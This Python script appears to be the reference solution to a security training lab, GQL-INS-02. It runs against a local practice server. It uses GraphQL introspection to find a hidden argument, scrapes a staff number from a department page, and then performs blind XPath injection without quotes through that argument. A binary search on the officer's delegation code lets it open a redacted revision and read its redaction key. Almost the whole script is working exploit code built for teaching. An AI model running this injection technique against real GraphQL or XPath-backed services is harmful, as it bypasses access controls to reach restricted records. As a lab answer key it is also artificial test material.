#!/usr/bin/env python3
"""GQL-INS-02 reference solution: document revisions for records officers, to a redaction key.

1. GraphQL introspection: Document.revisions takes an argument the web client never sends, asOfficer (a records
   officer's staff number), and Query.revision(id, delegation) opens withdrawn and redacted revisions; its
   delegation argument gives the code's format (DLG- followed by 8 digits).
2. The published history of the Gifts and Hospitality Policy (2024) says the Records Manager redacted revision 3.
   Page: /departments?code=LEGAL names the Records Manager and links their profile (E1015: staff number 1015).
3. GraphQL, blind, without quotes (XPath 1.0 techniques): the staff number is pasted into the officer predicate
   unquoted. "1015 and <condition>" lists the officers-only revisions when the condition holds (5 revisions)
   and only the published ones when it does not (3). The digits of the officer's delegation code are read with
   numeric comparisons on substring(@delegation,5), so no quote is needed.
4. GraphQL: revision(id: "DOC-2024-0040-R3", delegation) returns the redaction key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-02"
USERNAME = "jordan.reyes"
TITLE = "Gifts and Hospitality Policy (2024)"
MAX_OFFICER = 60
DOCUMENT_FIELDS = '{ __type(name: "Document") { fields { name args { name description } } } }'
QUERY_FIELDS = "{ __schema { queryType { fields { name args { name description } } } } }"
CODE_FORMAT = re.compile(r"\b([A-Z]{2,5}-) followed by (\d+) digits")
SEARCH = ("query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title } }")
REVISIONS = ("query ($id: ID!, $officer: ID) { document(id: $id) { id title "
             "revisions(asOfficer: $officer) { id number state editedBy note } } }")
OPEN = ("query ($id: ID!, $delegation: String!) { revision(id: $id, delegation: $delegation) "
        "{ id state date editedBy note redactionKey } }")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A bearer token for GraphQL, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def graphql(self, query, variables=None):
        status, text = self.http("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}),
                                 {"Content-Type": "application/json", "Authorization": f"Bearer {self.token}"})
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def error_text(reply):
    return "; ".join(e.get("message", "") for e in reply.get("errors") or []) or "no data"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)
    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)

    # Step 1 (GraphQL): the argument only introspection shows, and the query that opens revisions.
    fields = {f["name"]: f for f in ((c.graphql(DOCUMENT_FIELDS).get("data") or {}).get("__type") or {}).get("fields")
              or []}
    queries = {f["name"]: {a["name"]: a["description"] or "" for a in f["args"]} for f in
               (((c.graphql(QUERY_FIELDS).get("data") or {}).get("__schema") or {}).get("queryType") or {}).get("fields")
               or []}
    args_of = {a["name"]: a["description"] for a in (fields.get("revisions") or {}).get("args") or []}
    opener = queries.get("revision") or {}
    if "asOfficer" not in args_of or list(opener) != ["id", "delegation"]:
        finish(False, reason="introspection shows no Document.revisions(asOfficer) and revision(id, delegation)")
    code_format = CODE_FORMAT.search(opener["delegation"])
    if not code_format:
        finish(False, reason="the delegation argument does not describe the code's format")
    prefix, digits = code_format.group(1), int(code_format.group(2))
    log(f"Document.revisions(asOfficer); revision(id, delegation: {prefix} and {digits} digits)")

    # The document and its published history: who redacted which revision.
    found = (c.graphql(SEARCH, {"c": "<criteria><keywords>gifts hospitality</keywords></criteria>"}).get("data") or {})
    doc = next((d["id"] for d in found.get("searchDocuments") or [] if d["title"] == TITLE), None)
    if not doc:
        finish(False, reason=f"no {TITLE} in the Document Registry")

    def revisions(officer=None):
        reply = c.graphql(REVISIONS, {"id": doc, "officer": officer})
        document = (reply.get("data") or {}).get("document")
        if document is None:
            return None, error_text(reply)
        return document["revisions"], None

    published, problem = revisions()
    if published is None:
        finish(False, reason=f"no revision history for {doc}: {problem}")
    log(f"{doc} published revisions: {[(r['number'], r['state'], r['note']) for r in published]}")
    role = next((m.group(1) for r in published for m in [re.search(r"redacted by the ([A-Z][\w ]+?)(?: and|[.,(])",
                                                                   r["note"] or "")] if m), None)
    if not role:
        finish(False, reason="the published history does not say who redacted the document")

    # Step 2 (page): the Legal and Compliance page names the officer and links their profile.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    status, page = c.http("GET", "/departments?code=LEGAL", page=True)
    member = next(((eid, html.unescape(name)) for eid, name, title in re.findall(
        r'<a href="/employees/(E\d{4})">([^<]+)</a>\s*<span class="muted">([^<]*)</span>', page)
        if html.unescape(title).lower() == role.lower()), None)
    if status != 200 or not member:
        finish(False, reason=f"no {role} on /departments?code=LEGAL (HTTP {status})")
    number = member[0][1:]
    log(f"the {role} is {member[1]} ({member[0]}): staff number {number}")

    # Step 3 (GraphQL, blind without quotes): the length of the list answers each question.
    def ask(condition):
        officer = f"{number} and {condition}"
        if len(officer) > MAX_OFFICER or "'" in officer or '"' in officer:
            finish(False, reason=f"question over {MAX_OFFICER} characters or with a quote: {officer}")
        rows, problem = revisions(officer)
        if rows is None:
            finish(False, reason=f"the revision history refused the question: {problem}")
        return len(rows) > len(published)

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the revision list does not change with the staff number's condition")
    log("the staff number is evaluated: the list grows when the condition holds")
    start = len(prefix) + 1
    if not ask(f"string-length(@delegation)={len(prefix) + digits}") or not ask(f"substring(@delegation,{start})>=0"):
        finish(False, reason=f"the officer's delegation is not {prefix} and {digits} digits")
    lo, hi = 0, 10 ** digits
    while hi - lo > 1:
        mid = (lo + hi) // 2
        if ask(f"substring(@delegation,{start})>={mid}"):
            lo = mid
        else:
            hi = mid
    delegation = f"{prefix}{lo:0{digits}d}"
    log(f"delegation code: {delegation} ({c.calls} requests)")

    # Step 4 (GraphQL): the redacted revision, opened with the delegation code.
    officers = revisions(number)[0] or []
    redacted = next((r["id"] for r in officers if r["state"] == "redacted"), None)
    if not redacted:
        finish(False, reason="no redacted revision in the officers' view")
    reply = c.graphql(OPEN, {"id": redacted, "delegation": delegation})
    opened = (reply.get("data") or {}).get("revision")
    if not opened or not opened.get("redactionKey"):
        finish(False, reason=f"revision {redacted} did not open: {error_text(reply)}")
    finish(True, document=doc, revision=redacted, delegation_code=delegation, redaction_key=opened["redactionKey"])


if __name__ == "__main__":
    main()
